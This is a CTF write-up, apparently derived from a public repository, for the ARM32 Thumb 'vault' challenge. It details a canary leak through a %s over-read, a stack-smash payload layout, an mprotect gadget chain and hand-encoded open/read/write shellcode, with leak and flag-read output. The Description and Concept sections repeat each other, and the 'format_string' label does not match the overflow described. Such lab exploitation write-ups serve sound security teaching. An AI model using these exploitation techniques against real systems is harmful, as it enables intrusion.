# PWN#Alpha — ARM32 Thumb stack smash to mprotect + ORW

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-152AA9DE112EA92A`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWNALPHA.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNALPHA.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

PWN#Alpha — 170 points. Get a shell on the remote host and read the flag. The handout is a 32-bit ARM (Thumb-2) PIE called vault, dynamically linked against /lib/ld-linux-armhf.so.3 and stripped. The service prints a debug line containing a code pointer, asks for a name, greets it back with printf("Hello, %s\n", buf), then reads a second, longer message into the same stack buffer before printing Message received.. The remote has ASLR disabled: the PIE base is always 0x40000000 and the stack frame address is constant, but the stack canary changes on every connection, so it has to be leaked fresh each time.

## Concept

PWN#Alpha — 170 points. Get a shell on the remote host and read the flag. The handout is a 32-bit ARM (Thumb-2) PIE called vault, dynamically linked against /lib/ld-linux-armhf.so.3 and stripped. The service prints a debug line containing a code pointer, asks for a name, greets it back with printf("Hello, %s\n", buf), then reads a second, longer message into the same stack buffer before printing Message received.. The remote has ASLR disabled: the PIE base is always 0x40000000 and the stack frame address is constant, but the stack canary changes on every connection, so it has to be leaked fresh each time.

## Objective

Reproduce the documented solution for PWN#Alpha — ARM32 Thumb stack smash to mprotect + ORW and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The vulnerable function at 0x89a
- Leak 2 — canary, saved r7, saved lr
- Hidden mprotect gadget at 0x9c2
- 2. Lay out the 150-byte frame

## Tools

netcat, python, pwntools, strings, file, radare2, git

## Phases

### analysis: The vulnerable function at 0x89a

The function reads twice into the same 64-byte stack buffer at r7+4: The frame is: buf at buf+0, canary at buf+64, saved r7 at buf+68, saved return address at buf+72. The second read accepts 150 bytes, which is 78 bytes more than needed to reach the saved link register, and it accepts NUL bytes. The format strings and prompts live XOR-obfuscated in .data (4-byte key 0x91c4ef87); decoding them recovers the layout above:

**Expected:** 0x8bc  printf("[debug] build id: %p\n", base+0x945)   <- PIE leak
0x8c8  read(0, r7+4, 0x41)                            <- 65 bytes: one byte past the buffer
0x8d6  printf("Hello, %s\n", r7+4)                    <- %s over-read: canary + saved regs
0x8f2  read(0, r7+4, 0x96)                            <- 150 bytes: full stack smash
0x8fc  puts("Message received.")
...
Enter your name:
Leave a message for the vault keeper:
Message received.
[debug] build id: %p
Hello, %s

### analysis: Leak 2 — canary, saved r7, saved lr

The canary's low byte is 0x00, so a 64-byte name stops %s exactly at the canary. Sending 65 bytes overwrites that 0x00 and %s keeps printing: the three remaining canary bytes, the saved r7 (a stack address) and the low bytes of the saved lr, until it hits a NUL. The reply then ends with: so canary = 00 f7 a9 98, saved r7 = 0x3ffffbe0 and saved lr = ...0977 (0x40000977). buf sits 0x4c below the saved r7, giving buf = 0x3ffffb94 — constant on every connection. Because a canary byte may itself be 0

**Expected:** ...AAAAAAAA\xf7\xa9\x98\xe0\xfb\xff?w\t

### analysis: Hidden mprotect gadget at 0x9c2

The tail of the binary's obfuscation routine doubles as a usable gadget: It page-aligns r3, calls mprotect(page, 0x1000, RWX), then jumps to r3+1. Since bx with the low bit set switches to Thumb state, r3 = buf makes it land on buf in Thumb mode. That converts the stack page holding our buffer into executable memory and hands control to shellcode placed at the very start of the payload — no libc leak needed.

**Expected:** 0x9c2  mov  r0, r3
0x9c4  movw r1, #0xf000
0x9c8  movt r1, #0xffff
0x9cc  ands r0, r1          ; r0 = r3 & 0xfffff000  (page-align)
0x9ce  movs r1, #1
0x9d0  lsls r1, r1, #0xc    ; r1 = 0x1000
0x9d2  movs r2, #7          ; r2 = PROT_READ|WRITE|EXEC
0x9d4  movw r7, #0x7d       ; __NR_mprotect (125)
0x9d8  svc  #0
0x9da  add.w r3, r3, #1
0x9de  bx   r3

### analysis: 2. Lay out the 150-byte frame

The second read returns, the epilogue compares the canary, restores sp and pops the overwritten lr, and the chain runs.

**Expected:** buf+0   .. buf+35   Thumb shellcode (36 bytes, open/read/write)
buf+36  .. buf+39   0x90 filler
buf+40  .. buf+54   "/flag/flag.txt\0"
buf+64  .. buf+67   leaked canary
buf+68  .. buf+71   saved r7 (unused)
buf+72  .. buf+75   base+0x677   pop {r3, pc}
buf+76  .. buf+79   buf           -> r3
buf+80  .. buf+83   base+0x9c3   mprotect gadget (Thumb bit set)
buf+84  .. buf+149  filler

### exploitation: 3. Shellcode

The shellcode is hand-encoded Thumb (no cross-as or keystone was available on the analysis machine, so every encoding was brute-forced and verified with capstone). On entry r3 = buf+1, so add.w r3, r3, #0x27 points r3 at the path string at buf+40:

**Expected:** add.w r3, r3, #0x27   ; r3 = buf+40 (path)
mov   r0, r3
movs  r1, #0
movs  r2, #0
movs  r7, #5          ; open(path, 0, 0)
svc   #0
add.w r1, r3, #40     ; buf+80
movs  r2, #250
movs  r7, #3          ; read(fd, buf+80, 250)  - fd still in r0
svc   #0
movs  r0, #1
add.w r1, r3, #40
movs  r2, #250
movs  r7, #4          ; write(1, buf+80, 250)
svc   #0

### analysis: Result

Leak behaviour on the remote (65-byte name): The bytes after the 65 As are the canary tail f7 a9 98, the saved r7 e0 fb ff 3f (0x3ffffbe0), and the low bytes of the saved lr 77 09. Path discovery. An open-only probe that writes the returned fd back: /flag opens, but reading it fails, so it is a directory: Final read of /flag/flag.txt (the 250-byte dump is cut after the newline for width; the rest is the stale D padding and stack words that were already in the buffer): Re-run of the consolidated

**Expected:** BANNER: b'[debug] build id: 0x40000945\nEnter your name: '
RESP raw: b'Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xf7\xa9\x98\xe0\xfb\xff?w\t\nLeave'
...
/bin/sh          open->5
/etc/passwd      open->5
/flag            open->5
/flag.txt        open->-2
...
== /flag (tries=0) fd=5 read=-21
files in /flag: ['.', '..', 'flag.txt']
...
=== /flag/flag.txt ===
b'<REDACTED_FLAG>\nDDDDDDDDDDDDDDDDDDDDDDDDDDDD\x00\x00...'
--- clean ---
<REDACTED_FLAG>
...
[+] attempts=1 base=0x40000000 buf=0x3ffffb94
[+] FLAG -> <REDACTED_FLAG>

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWNALPHA.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNALPHA.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
